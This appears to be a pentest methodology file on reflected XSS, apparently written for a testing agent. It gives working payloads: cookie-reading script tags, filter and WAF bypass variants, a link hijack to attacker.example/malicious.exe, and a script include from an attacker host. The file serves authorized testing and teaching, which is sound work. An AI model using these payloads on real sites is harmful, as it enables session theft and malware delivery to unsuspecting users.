# Reflected XSS (WSTG-INPV-01)

Find a user-controlled value echoed back into the response without adequate output encoding, and demonstrate script execution in the victim's browser via a single crafted request/link.

**Enumerate input vectors first**: every param, hidden field, header, and predefined radio/select value the app accepts — use a proxy to see what JS/hidden-field editing hides from plain browsing. **Probe each** with harmless-but-diagnostic payloads:
```
<script>alert(123)</script>
"><script>alert(document.cookie)</script>
```

**Check impact by inspecting the actual returned HTML**, not just whether a popup fired — confirm which special characters survived unencoded. Key HTML-context characters that should be entity-encoded: `>` `<` `&` `'` `"`. In a JS-string context: `\n` `\r` `'` `"` `\` `\uXXXX`.

**Impact framing beyond the alert box** (what you may run: `stored.md` § What an XSS may prove beyond a marker): keyloggers, cookie/clipboard
theft, in-page content rewriting (e.g. hijacking every link on the page):
```
<script>window.onload = function() {
  var AllLinks = document.getElementsByTagName("a");
  AllLinks[0].href = "https://attacker.example/malicious.exe";
}</script>
```

### Filter/WAF Bypass Techniques

**Attribute-context breakout** — no `<script>` or even `<`/`>` needed if
input lands inside an attribute value:
```html
<input type="text" name="state" value="INPUT_FROM_USER">
```
```
" onfocus="alert(document.cookie)
```

**Case/whitespace/encoding variation** against naive signature filters:
```
"><script >alert(document.cookie)</script >
"><ScRiPt>alert(document.cookie)</ScRiPt>
"%3cscript%3ealert(document.cookie)%3c/script%3e
```

**Non-recursive filter bypass** — sanitization that strips `<script>` once, not iteratively, leaves the inner tag behind after stripping (strip the inner `<script>` and what remains reassembles into `<script>...</script>`):
```
<scr<script>ipt>alert(document.cookie)</script>
```

**Regex-gap bypass** — a filter targeting `<script[^>]+src` (blocking
external-script inclusion specifically) can be defeated by injecting a
literal `>` inside an attribute between `script` and `src`:
```
https://example/?var=<SCRIPT%20a=">"%20SRC="https://attacker/xss.js"></SCRIPT>
```

**HTTP Parameter Pollution (HPP)** — split the payload across multiple same-named parameters; works depending on how the target stack concatenates duplicate params (some concatenate with `,`, some take first/last, some join with no separator — test the target's behavior first):
```
Normal:  https://example/page.php?param=<script>[...]</script>
Via HPP: https://example/page.php?param=<script&param=>[...]</&param=script>
```

Gray-box: with partial knowledge of input handling/sanitization, focus
directly on whatever sanitization function is used and whether it's
applied consistently across every vector, not just the obvious ones.

### CSP evaluation and bypass

Full per-directive matrix, Trusted Types and honest "blocked by CSP" reporting: `csp.md`. Sanitizer fingerprinting and mXSS classes: `sanitizers-mxss.md`. Evaluate what the CSP actually blocks before concluding XSS impact is nil (all enforced policies apply; report-only does not block). An XSS inside a bypassable CSP is the XSS finding; the CSP weakness is a separate defense-in-depth finding (`web-config`'s CSP section owns the framing: `skill_ref('web-config', 'csp-cache')`). Script blocked is not "not exploitable": surviving HTML injection may still allow dangling-markup exfiltration, and Trusted Types governs only DOM sinks → `skill_ref('web-client-side', 'xss-html-css')`.

### mXSS (mutation XSS) — when the sanitizer's parse differs from the browser's

Tells: a sanitizer that looks solid (DOMPurify-class) but a render path that round-trips the sanitized string through a second `innerHTML` assignment; table/`<svg>`/`<math>` nesting contexts where the browser's tree-building rules differ from a standard parse. **DOMPurify-specific and client-side DOM mXSS/DOM-clobbering detail lives in `web-client-side`** (`skill_ref('web-client-side', 'xss-html-css')`) — if the sink is client-side DOM or a sanitizer bypass, that reference owns the technique; this file covers server-rendered reflection.

### Contextual encoding — the payload must match the sink's context

Before iterating on filter bypasses, confirm the *context* the reflection lands in (HTML body, quoted/unquoted attribute, `<script>` string, template literal, comment, URL attribute). Ask at each reflection point which characters the app lets through and what context they land in, then pick the minimal breakout. Per-context payloads (RCDATA, JS handler entity decoding, SVG/MathML, JSON/`Content-Type` sniffing, header reflection, no-parenthesis variants): `context-payloads.md`.
